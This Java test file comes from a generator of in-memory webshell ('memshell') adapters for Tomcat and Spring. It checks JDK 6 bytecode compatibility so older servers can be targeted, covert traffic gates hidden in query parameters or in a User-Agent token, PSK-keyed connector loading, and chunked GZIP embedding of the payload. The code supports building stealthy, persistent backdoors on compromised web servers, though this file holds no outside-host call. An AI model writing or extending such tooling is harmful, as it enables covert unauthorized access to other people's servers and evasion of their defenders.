package com.noone.javagen.adapter;

import com.noone.javagen.Main;
import com.noone.javagen.NoOneConnectorToolConfig;
import com.reajason.javaweb.memshell.MemShellResult;
import com.reajason.javaweb.memshell.ShellType;
import com.reajason.javaweb.memshell.config.InjectorConfig;
import com.reajason.javaweb.memshell.config.ShellConfig;
import org.junit.jupiter.api.Test;
import org.objectweb.asm.ClassReader;
import org.objectweb.asm.ClassVisitor;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.FieldVisitor;
import org.objectweb.asm.Handle;
import org.objectweb.asm.MethodVisitor;
import org.objectweb.asm.Opcodes;
import org.objectweb.asm.Type;

import javax.servlet.ReadListener;
import javax.servlet.ServletInputStream;
import javax.servlet.http.HttpServletRequest;
import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.atomic.AtomicBoolean;

import static org.junit.jupiter.api.Assertions.*;

class AdapterOptimizationTest {

    private static final String TEST_PSK = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    private static final class AdapterSpec {
        final String label;
        final String server;
        final String javaxShellType;
        final String jakartaShellType;

        AdapterSpec(String label, String server, String javaxShellType, String jakartaShellType) {
            this.label = label;
            this.server = server;
            this.javaxShellType = javaxShellType;
            this.jakartaShellType = jakartaShellType;
        }
    }

    private static final List<AdapterSpec> ALL_ADAPTERS = Arrays.asList(
            new AdapterSpec("TomcatFilter", "Tomcat", ShellType.FILTER, ShellType.JAKARTA_FILTER),
            new AdapterSpec("TomcatValve", "Tomcat", ShellType.VALVE, ShellType.JAKARTA_VALVE),
            new AdapterSpec("TomcatListener", "Tomcat", ShellType.LISTENER, ShellType.JAKARTA_LISTENER),
            new AdapterSpec("TomcatServlet", "Tomcat", ShellType.SERVLET, ShellType.JAKARTA_SERVLET),
            new AdapterSpec("SpringInterceptor", "SpringWebMvc",
                    ShellType.SPRING_WEBMVC_INTERCEPTOR, ShellType.SPRING_WEBMVC_JAKARTA_INTERCEPTOR),
            new AdapterSpec("SpringController", "SpringWebMvc",
                    ShellType.SPRING_WEBMVC_CONTROLLER_HANDLER, ShellType.SPRING_WEBMVC_JAKARTA_CONTROLLER_HANDLER)
    );

    private static byte[] loadEmbeddedConnector() throws IOException {
        try (InputStream in = Main.class.getResourceAsStream("/META-INF/noone/NoOneConnector.class")) {
            assertNotNull(in, "embedded NoOneConnector.class missing");
            return in.readAllBytes();
        }
    }

    private static byte[] generateAdapterBytes(
            String server,
            String shellType,
            boolean jakarta,
            int targetJdk,
            String className,
            String mode,
            String gateName,
            String gateValue,
            byte[] connectorBytes
    ) throws Exception {
        ShellConfig config = ShellConfig.builder()
                .server(server)
                .shellTool("NoOne")
                .shellType(shellType)
                .targetJreVersion(44 + targetJdk)
                .jakarta(jakarta)
                .shrink(true)
                .debug(false)
                .build();
        InjectorConfig injector = InjectorConfig.builder()
                .shellClassName(className)
                .injectorClassName(className + "Injector")
                .urlPattern("/*")
                .build();
        NoOneConnectorToolConfig tool = new NoOneConnectorToolConfig();
        tool.setShellClassName(className);
        tool.setPskHex(TEST_PSK);
        tool.setTrafficMode(mode);
        tool.setTrafficName(gateName);
        tool.setTrafficValue(gateValue);
        tool.setConnectorBase64(Base64.getEncoder().encodeToString(connectorBytes));
        MemShellResult result = Main.generateConnector(config, injector, tool);
        return result.getShellBytes();
    }

    private static Class<?> defineGenerated(byte[] bytes) {
        return new SingleClassLoader(AdapterOptimizationTest.class.getClassLoader()).define(bytes);
    }

    // ------------------------------------------------------------------------
    // 1. JDK 6 / 7 / 8 / 17 bytecode compatibility & self-contained audit
    // ------------------------------------------------------------------------

    @Test
    void allSixAdaptersHaveJdk6CompatibleSelfContainedBytecode() throws Exception {
        byte[] connectorBytes = loadEmbeddedConnector();
        int[] javaxTargets = new int[]{6, 7, 8};

        for (AdapterSpec spec : ALL_ADAPTERS) {
            for (int jdk : javaxTargets) {
                String clsName = "test.audit." + spec.label + "Jdk" + jdk;
                byte[] bytes = generateAdapterBytes(
                        spec.server, spec.javaxShellType, false, jdk, clsName,
                        "req_param", "nn_gate", "secret", connectorBytes
                );
                auditClassBytecode(bytes, 44 + jdk, false, spec.label + " JDK " + jdk);
            }

            String jakartaClsName = "test.audit." + spec.label + "Jakarta17";
            byte[] jakartaBytes = generateAdapterBytes(
                    spec.server, spec.jakartaShellType, true, 17, jakartaClsName,
                    "header", "X-Gate", "secret", connectorBytes
            );
            auditClassBytecode(jakartaBytes, 44 + 17, true, spec.label + " Jakarta JDK 17");
        }
    }

    private static void auditClassBytecode(byte[] classBytes, int expectedMajor, boolean expectJakarta, String label) {
        ClassReader cr = new ClassReader(classBytes);
        int major = ((classBytes[6] & 0xFF) << 8) | (classBytes[7] & 0xFF);
        assertEquals(expectedMajor, major, label + ": classfile major version mismatch");

        List<String> violations = new ArrayList<>();
        String[] superNameHolder = new String[1];

        cr.accept(new ClassVisitor(Opcodes.ASM9) {
            @Override
            public void visit(int version, int access, String name, String signature, String superName, String[] interfaces) {
                superNameHolder[0] = superName;
                checkTypeRef(superName, "superclass", violations, expectJakarta);
                if (interfaces != null) {
                    for (String itf : interfaces) {
                        checkTypeRef(itf, "interface", violations, expectJakarta);
                    }
                }
            }

            @Override
            public FieldVisitor visitField(int access, String name, String descriptor, String signature, Object value) {
                checkTypeRef(descriptor, "field:" + name, violations, expectJakarta);
                return null;
            }

            @Override
            public MethodVisitor visitMethod(int access, String name, String descriptor, String signature, String[] exceptions) {
                checkTypeRef(descriptor, "method:" + name, violations, expectJakarta);
                return new MethodVisitor(Opcodes.ASM9) {
                    @Override
                    public void visitMethodInsn(int opcode, String owner, String mName, String mDesc, boolean isInterface) {
                        checkTypeRef(owner, "call:" + name + "->" + owner + "." + mName, violations, expectJakarta);
                        checkTypeRef(mDesc, "callDesc:" + name + "->" + owner + "." + mName, violations, expectJakarta);
                        if ("addSuppressed".equals(mName)) {
                            violations.add(label + ": uses JDK 7+ Throwable.addSuppressed in " + name);
                        }
                        if ("getContentLengthLong".equals(mName)) {
                            violations.add(label + ": uses Servlet 3.1 getContentLengthLong in " + name);
                        }
                        if ("javax/servlet/http/HttpServletResponse".equals(owner)
                                && ("getHeader".equals(mName)
                                || "getHeaders".equals(mName)
                                || "getHeaderNames".equals(mName)
                                || "getStatus".equals(mName))) {
                            violations.add(label + ": uses Servlet 3.0+ HttpServletResponse." + mName + " in " + name);
                        }
                    }

                    @Override
                    public void visitFieldInsn(int opcode, String owner, String fName, String fDesc) {
                        checkTypeRef(owner, "fieldInsn:" + name, violations, expectJakarta);
                        checkTypeRef(fDesc, "fieldInsnDesc:" + name, violations, expectJakarta);
                    }

                    @Override
                    public void visitTypeInsn(int opcode, String type) {
                        checkTypeRef(type, "typeInsn:" + name, violations, expectJakarta);
                    }

                    @Override
                    public void visitInvokeDynamicInsn(String indyName, String indyDesc, Handle bsm, Object... bsmArgs) {
                        violations.add(label + ": uses invokedynamic (" + indyName + ") in " + name);
                    }

                    @Override
                    public void visitLdcInsn(Object value) {
                        if (value instanceof String) {
                            int utf8Len = ((String) value).getBytes(StandardCharsets.UTF_8).length;
                            if (utf8Len > 32768) {
                                violations.add(label + ": string constant too large (" + utf8Len + " bytes) in " + name);
                            }
                        } else if (value instanceof Type) {
                            checkTypeRef(((Type) value).getDescriptor(), "ldcType:" + name, violations, expectJakarta);
                        }
                    }
                };
            }
        }, 0);

        assertEquals("java/lang/ClassLoader", superNameHolder[0],
                label + ": flattened adapter must extend java/lang/ClassLoader directly");
        assertTrue(violations.isEmpty(), label + " bytecode violations: " + violations);
    }

    private static void checkTypeRef(String ref, String where, List<String> violations, boolean expectJakarta) {
        if (ref == null) return;
        if (ref.contains("NoOneAdapterBase")) {
            violations.add("leaked NoOneAdapterBase reference at " + where + ": " + ref);
        }
        if (ref.contains("java/util/Base64")) {
            violations.add("uses JDK 8+ java.util.Base64 at " + where + ": " + ref);
        }
        if (ref.contains("java/nio/charset/StandardCharsets")) {
            violations.add("uses JDK 7+ StandardCharsets at " + where + ": " + ref);
        }
        if (ref.contains("java/lang/invoke")) {
            violations.add("uses JDK 7+ java.lang.invoke at " + where + ": " + ref);
        }
        if (expectJakarta && ref.contains("javax/servlet/")) {
            violations.add("unrelocated javax/servlet reference in jakarta artifact at " + where + ": " + ref);
        }
    }

    // ------------------------------------------------------------------------
    // 2. Pure-Java Base64 decoder roundtrip
    // ------------------------------------------------------------------------

    @Test
    void pureJavaBase64DecoderMatchesStandardBase64() {
        assertArrayEquals(new byte[0], NoOneAdapterBase.decodeBase64(""));
        assertArrayEquals(new byte[0], NoOneAdapterBase.decodeBase64(null));
        assertArrayEquals("M".getBytes(StandardCharsets.US_ASCII), NoOneAdapterBase.decodeBase64("TQ=="));
        assertArrayEquals("Ma".getBytes(StandardCharsets.US_ASCII), NoOneAdapterBase.decodeBase64("TWE="));
        assertArrayEquals("Man".getBytes(StandardCharsets.US_ASCII), NoOneAdapterBase.decodeBase64("TWFu"));
        assertArrayEquals("Man".getBytes(StandardCharsets.US_ASCII), NoOneAdapterBase.decodeBase64("TW\r\n Fu"));

        Random rng = new Random(20261211L);
        for (int len : new int[]{1, 2, 3, 4, 5, 17, 63, 64, 65, 255, 1024}) {
            byte[] raw = new byte[len];
            rng.nextBytes(raw);
            String b64 = Base64.getEncoder().encodeToString(raw);
            assertArrayEquals(raw, NoOneAdapterBase.decodeBase64(b64), "mismatch for len=" + len);
        }
    }

    @Test
    void base64UrlAndHexDecodersRejectMalformedInput() {
        assertArrayEquals(new byte[]{1, 2}, NoOneAdapterBase.decodeBase64Url("AQI"));
        assertArrayEquals(new byte[]{1, 2}, NoOneAdapterBase.decodeBase64Url("AQI="));
        assertNull(NoOneAdapterBase.decodeBase64Url("AQI+"));
        assertNull(NoOneAdapterBase.decodeBase64Url("A"));
    }

    // ------------------------------------------------------------------------
    // 3. req_param & header traffic gate edge cases across ALL 6 generated adapters
    // ------------------------------------------------------------------------

    @Test
    void allSixAdaptersHandleMalformedQueryParamsAndMultiValueParamsConsistently() throws Exception {
        byte[] connectorBytes = loadEmbeddedConnector();

        for (AdapterSpec spec : ALL_ADAPTERS) {
            byte[] bytes = generateAdapterBytes(
                    spec.server, spec.javaxShellType, false, 8,
                    "test.gate." + spec.label + "ReqParam",
                    "req_param", "nn_gate", "sec+ret 1", connectorBytes
            );
            Class<?> cls = defineGenerated(bytes);
            Method matches = cls.getDeclaredMethod("matchesTraffic", HttpServletRequest.class);
            matches.setAccessible(true);

            // Preceding malformed percent-encoding must NOT short-circuit valid subsequent nn_gate
            assertTrue((Boolean) matches.invoke(null, mockRequest("POST", "bad=%ZZ&nn_gate=sec%2Bret%201", null, -1, null)),
                    spec.label + ": malformed preceding %ZZ should continue");
            assertTrue((Boolean) matches.invoke(null, mockRequest("POST", "broken=%2&other=1&nn_gate=sec%2Bret%201", null, -1, null)),
                    spec.label + ": truncated preceding %2 should continue");

            // Multi-value same-name param: first value mismatches, second value matches
            assertTrue((Boolean) matches.invoke(null, mockRequest("POST", "nn_gate=foo&nn_gate=sec%2Bret%201", null, -1, null)),
                    spec.label + ": multi-value same-name param should match later occurrence");
            assertTrue((Boolean) matches.invoke(null, mockRequest("POST", "nn_gate=%ZZ&nn_gate=sec%2Bret%201", null, -1, null)),
                    spec.label + ": malformed first target value should continue to second valid occurrence");

            // Multi-value where none match -> false
            assertFalse((Boolean) matches.invoke(null, mockRequest("POST", "nn_gate=foo&nn_gate=bar", null, -1, null)),
                    spec.label + ": mismatched multi-value params must return false");

            // Encoded parameter key & empty segments
            assertTrue((Boolean) matches.invoke(null, mockRequest("POST", "&&nn%5Fgate=sec%2Bret%201&tail=1", null, -1, null)),
                    spec.label + ": URL-encoded key and empty segments should match");

            // Non-POST must always be rejected
            assertFalse((Boolean) matches.invoke(null, mockRequest("GET", "nn_gate=sec%2Bret%201", null, -1, null)),
                    spec.label + ": GET must never match");

            // Header mode multi-value headers
            byte[] hdrBytes = generateAdapterBytes(
                    spec.server, spec.javaxShellType, false, 8,
                    "test.gate." + spec.label + "Header",
                    "header", "X-Gate", "secret", connectorBytes
            );
            Class<?> hdrCls = defineGenerated(hdrBytes);
            Method hdrMatches = hdrCls.getDeclaredMethod("matchesTraffic", HttpServletRequest.class);
            hdrMatches.setAccessible(true);

            Map<String, List<String>> multiHeaders = new LinkedHashMap<>();
            multiHeaders.put("X-Gate", Arrays.asList("wrong", "secret"));
            assertTrue((Boolean) hdrMatches.invoke(null, mockRequest("POST", null, multiHeaders, -1, null)),
                    spec.label + ": multi-value header should match later value");

            // Header mode substring match inside realistic User-Agent
            byte[] uaBytes = generateAdapterBytes(
                    spec.server, spec.javaxShellType, false, 8,
                    "test.gate." + spec.label + "UserAgent",
                    "header", "User-Agent", "aBcDeF", connectorBytes
            );
            Class<?> uaCls = defineGenerated(uaBytes);
            Method uaMatches = uaCls.getDeclaredMethod("matchesTraffic", HttpServletRequest.class);
            uaMatches.setAccessible(true);

            Map<String, List<String>> fakeUaHeaders = new LinkedHashMap<>();
            fakeUaHeaders.put("User-Agent", Arrays.asList(
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko; aBcDeF) Version/18.2 Safari/605.1.15"
            ));
            assertTrue((Boolean) uaMatches.invoke(null, mockRequest("POST", null, fakeUaHeaders, -1, null)),
                    spec.label + ": User-Agent containing gate token should match");

            Map<String, List<String>> wrongCaseUaHeaders = new LinkedHashMap<>();
            wrongCaseUaHeaders.put("User-Agent", Arrays.asList(
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko; abcdef) Version/18.2 Safari/605.1.15"
            ));
            assertFalse((Boolean) uaMatches.invoke(null, mockRequest("POST", null, wrongCaseUaHeaders, -1, null)),
                    spec.label + ": User-Agent with wrong-case token must not match");

            Map<String, List<String>> plainUaHeaders = new LinkedHashMap<>();
            plainUaHeaders.put("User-Agent", Arrays.asList(
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15"
            ));
            assertFalse((Boolean) uaMatches.invoke(null, mockRequest("POST", null, plainUaHeaders, -1, null)),
                    spec.label + ": plain User-Agent without gate token must not match");
        }
    }

    // ------------------------------------------------------------------------
    // 4. getConnector() parent ClassLoader & no-LinkageError recovery
    // ------------------------------------------------------------------------

    @Test
    void generatedAdapterUsesContextClassLoaderAsParent() throws Exception {
        byte[] connectorBytes = loadEmbeddedConnector();
        byte[] bytes = generateAdapterBytes(
                "Tomcat", ShellType.FILTER, false, 8,
                "test.cl.ParentLoaderFilter", "header", "X-Gate", "secret", connectorBytes
        );
        Class<?> cls = defineGenerated(bytes);

        ClassLoader sentinelTccl = new ClassLoader(AdapterOptimizationTest.class.getClassLoader()) {};
        ClassLoader prevTccl = Thread.currentThread().getContextClassLoader();
        try {
            Thread.currentThread().setContextClassLoader(sentinelTccl);
            Object instance = cls.getConstructor().newInstance();
            assertSame(sentinelTccl, ((ClassLoader) instance).getParent(),
                    "Adapter ClassLoader parent must prefer Thread context ClassLoader");
        } finally {
            Thread.currentThread().setContextClassLoader(prevTccl);
        }
    }

    @Test
    void getConnectorDoesNotThrowLinkageErrorAfterConstructorFailure() throws Exception {
        // Synthesize a minimal NoOneConnector class whose constructor fails on the 1st call and succeeds on the 2nd
        FlakyConnectorTrigger.failFirst.set(true);
        byte[] flakyConnectorBytes = buildFlakyNoOneConnectorClassBytes();

        byte[] adapterBytes = generateAdapterBytes(
                "Tomcat", ShellType.FILTER, false, 8,
                "test.cl.NoLinkageErrorFilter", "header", "X-Gate", "secret", flakyConnectorBytes
        );
        Class<?> adapterCls = defineGenerated(adapterBytes);
        Object adapter = adapterCls.getConstructor().newInstance();
        Method getConnector = adapterCls.getDeclaredMethod("getConnector");
        getConnector.setAccessible(true);

        // 1st call: defineClass("NoOneConnector") succeeds, constructor throws RuntimeException
        InvocationTargetException firstErr = assertThrows(InvocationTargetException.class, () -> getConnector.invoke(adapter));
        assertTrue(firstErr.getCause() instanceof InvocationTargetException);
        assertEquals("transient-init-failure", firstErr.getCause().getCause().getMessage());

        // 2nd call: must reuse already-defined NoOneConnector class without LinkageError and succeed!
        Object connector = assertDoesNotThrow(() -> getConnector.invoke(adapter));
        assertNotNull(connector);
        assertEquals("NoOneConnector", connector.getClass().getName());
        assertSame(connector, getConnector.invoke(adapter));
    }

    public static final class FlakyConnectorTrigger {
        public static final AtomicBoolean failFirst = new AtomicBoolean(true);

        public static void check() {
            if (failFirst.compareAndSet(true, false)) {
                throw new IllegalStateException("transient-init-failure");
            }
        }
    }

    private static byte[] buildFlakyNoOneConnectorClassBytes() {
        String triggerInternal = FlakyConnectorTrigger.class.getName().replace('.', '/');
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS | ClassWriter.COMPUTE_FRAMES);
        cw.visit(Opcodes.V1_6, Opcodes.ACC_PUBLIC, "NoOneConnector", null, "java/lang/Object", null);
        MethodVisitor mv = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "([B)V", null, null);
        mv.visitCode();
        mv.visitVarInsn(Opcodes.ALOAD, 0);
        mv.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        mv.visitMethodInsn(Opcodes.INVOKESTATIC, triggerInternal, "check", "()V", false);
        mv.visitInsn(Opcodes.RETURN);
        mv.visitMaxs(0, 0);
        mv.visitEnd();
        cw.visitEnd();
        return cw.toByteArray();
    }

    // ------------------------------------------------------------------------
    // 5. Content-Length pre-check before touching InputStream across ALL 6 adapters
    // ------------------------------------------------------------------------

    @Test
    void allSixAdaptersPrecheckContentLengthBeforeReadingStream() throws Exception {
        byte[] connectorBytes = loadEmbeddedConnector();

        for (AdapterSpec spec : ALL_ADAPTERS) {
            byte[] bytes = generateAdapterBytes(
                    spec.server, spec.javaxShellType, false, 8,
                    "test.clen." + spec.label, "header", "X-Gate", "secret", connectorBytes
            );
            Class<?> cls = defineGenerated(bytes);
            Method readBody = cls.getDeclaredMethod("readBody", HttpServletRequest.class);
            readBody.setAccessible(true);

            // Below minimum frame size (10 < 31): must reject WITHOUT calling getInputStream()
            assertNull(readBody.invoke(null, mockRequest("POST", null, null, 10, null)),
                    spec.label + ": short Content-Length must short-circuit before stream read");

            // Above maximum frame size (6 MiB > 5 MiB): must reject WITHOUT calling getInputStream()
            assertNull(readBody.invoke(null, mockRequest("POST", null, null, 6 * 1024 * 1024, null)),
                    spec.label + ": oversized Content-Length must short-circuit before stream read");

            // >2GB Content-Length header where getContentLength() returns -1
            Map<String, List<String>> hugeHeader = Collections.singletonMap("Content-Length", Collections.singletonList("9999999999"));
            assertNull(readBody.invoke(null, mockRequest("POST", null, hugeHeader, -1, null)),
                    spec.label + ": >2GB Content-Length header must short-circuit before stream read");

            // Invalid non-numeric Content-Length header
            Map<String, List<String>> badHeader = Collections.singletonMap("Content-Length", Collections.singletonList("invalid"));
            assertNull(readBody.invoke(null, mockRequest("POST", null, badHeader, -1, null)),
                    spec.label + ": invalid Content-Length header must short-circuit before stream read");

            // Valid chunked transfer (getContentLength == -1, no header) with 48 bytes -> succeeds
            byte[] payload = new byte[48];
            Arrays.fill(payload, (byte) 0x5A);
            byte[] read = (byte[]) readBody.invoke(null, mockRequest("POST", null, null, -1, payload));
            assertArrayEquals(payload, read, spec.label + ": chunked valid body must be read");
        }
    }

    // ------------------------------------------------------------------------
    // 6. Large (>64KB) connector payload -> GZIP + multi-chunk constant-pool safe
    // ------------------------------------------------------------------------

    @Test
    void largeConnectorPayloadExceeding64KBConstantPoolLimitRoundtripsCleanly() throws Exception {
        // 6a. 96KB incompressible random payload directly through NoOneConnectorGenerator:
        // proves multi-chunk cfgConnectorChunks() splits >65,535-byte Base64 safely.
        byte[] incompressiblePayload = new byte[96 * 1024];
        new Random(42L).nextBytes(incompressiblePayload);

        ShellConfig rawCfg = ShellConfig.builder()
                .server("Tomcat")
                .shellTool("NoOne")
                .shellType(ShellType.FILTER)
                .targetJreVersion(50) // JDK 6
                .jakarta(false)
                .shrink(true)
                .debug(false)
                .build();
        NoOneConnectorToolConfig rawTool = new NoOneConnectorToolConfig();
        rawTool.setShellClassName("test.large.HugeIncompressibleFilter");
        rawTool.setShellTemplateClassName(NoOneFilterAdapter.class.getName());
        rawTool.setPskHex(TEST_PSK);
        rawTool.setTrafficMode("header");
        rawTool.setTrafficName("X-Gate");
        rawTool.setTrafficValue("secret");
        rawTool.setConnectorBase64(Base64.getEncoder().encodeToString(incompressiblePayload));

        byte[] adapterBytes = new com.noone.javagen.NoOneConnectorGenerator(rawCfg, rawTool).getBytes();
        auditClassBytecode(adapterBytes, 50, false, "HugeIncompressibleFilter");

        Class<?> cls = defineGenerated(adapterBytes);
        Method chunksMethod = cls.getDeclaredMethod("cfgConnectorChunks");
        chunksMethod.setAccessible(true);
        String[] chunks = (String[]) chunksMethod.invoke(null);
        assertTrue(chunks.length > 4, "96KB random payload should split into multiple <=16KB chunks, got " + chunks.length);
        for (String chunk : chunks) {
            assertTrue(chunk.length() <= 16384, "chunk exceeded 16384 chars: " + chunk.length());
        }

        Method loadMethod = cls.getDeclaredMethod("loadConnectorBytes");
        loadMethod.setAccessible(true);
        byte[] restored = (byte[]) loadMethod.invoke(null);
        assertArrayEquals(incompressiblePayload, restored, "GZIP + chunked Base64 roundtrip must preserve exact bytes");

        // 6b. 72KB realistic bytecode-like payload (>96KB raw Base64, previously crashed FixedValue with UTF8 string too large)
        // end-to-end through full MemShellGenerator (Connector + Injector).
        byte[] realConnector = loadEmbeddedConnector();
        byte[] expandedBytecode = new byte[72 * 1024];
        for (int off = 0; off < expandedBytecode.length; off += realConnector.length) {
            int copy = Math.min(realConnector.length, expandedBytecode.length - off);
            System.arraycopy(realConnector, 0, expandedBytecode, off, copy);
        }
        byte[] fullGenerated = generateAdapterBytes(
                "Tomcat", ShellType.FILTER, false, 6,
                "test.large.ExpandedConnectorFilter", "header", "X-Gate", "secret", expandedBytecode
        );
        auditClassBytecode(fullGenerated, 50, false, "ExpandedConnectorFilter");
        Class<?> fullCls = defineGenerated(fullGenerated);
        Method fullLoad = fullCls.getDeclaredMethod("loadConnectorBytes");
        fullLoad.setAccessible(true);
        assertArrayEquals(expandedBytecode, (byte[]) fullLoad.invoke(null),
                "Full generator pipeline must roundtrip 72KB bytecode payload via GZIP + chunks");
    }

    // ------------------------------------------------------------------------
    // Helpers
    // ------------------------------------------------------------------------

    private static HttpServletRequest mockRequest(
            final String method,
            final String queryString,
            final Map<String, List<String>> headers,
            final int contentLength,
            final byte[] bodyOrNullForFailOnRead
    ) {
        return (HttpServletRequest) Proxy.newProxyInstance(
                AdapterOptimizationTest.class.getClassLoader(),
                new Class<?>[]{HttpServletRequest.class},
                (proxy, m, args) -> {
                    switch (m.getName()) {
                        case "getMethod":
                            return method;
                        case "getQueryString":
                            return queryString;
                        case "getContentLength":
                            return contentLength;
                        case "getHeader": {
                            if (headers == null || args == null || args.length == 0) return null;
                            String target = String.valueOf(args[0]);
                            for (Map.Entry<String, List<String>> e : headers.entrySet()) {
                                if (e.getKey().equalsIgnoreCase(target) && !e.getValue().isEmpty()) {
                                    return e.getValue().get(0);
                                }
                            }
                            return null;
                        }
                        case "getHeaders": {
                            if (headers == null || args == null || args.length == 0) {
                                return Collections.emptyEnumeration();
                            }
                            String target = String.valueOf(args[0]);
                            for (Map.Entry<String, List<String>> e : headers.entrySet()) {
                                if (e.getKey().equalsIgnoreCase(target)) {
                                    return Collections.enumeration(e.getValue());
                                }
                            }
                            return Collections.emptyEnumeration();
                        }
                        case "getInputStream": {
                            if (bodyOrNullForFailOnRead == null) {
                                throw new AssertionError("getInputStream() must not be invoked when Content-Length precheck rejects request");
                            }
                            return new ByteArrayServletInputStream(bodyOrNullForFailOnRead);
                        }
                        default:
                            return null;
                    }
                }
        );
    }

    private static final class ByteArrayServletInputStream extends ServletInputStream {
        private final ByteArrayInputStream delegate;

        ByteArrayServletInputStream(byte[] data) {
            this.delegate = new ByteArrayInputStream(data);
        }

        @Override
        public boolean isFinished() {
            return delegate.available() == 0;
        }

        @Override
        public boolean isReady() {
            return true;
        }

        @Override
        public void setReadListener(ReadListener readListener) {
        }

        @Override
        public int read() {
            return delegate.read();
        }

        @Override
        public int read(byte[] b, int off, int len) {
            return delegate.read(b, off, len);
        }
    }

    private static final class SingleClassLoader extends ClassLoader {
        SingleClassLoader(ClassLoader parent) {
            super(parent);
        }

        Class<?> define(byte[] bytes) {
            return defineClass(null, bytes, 0, bytes.length);
        }
    }
}
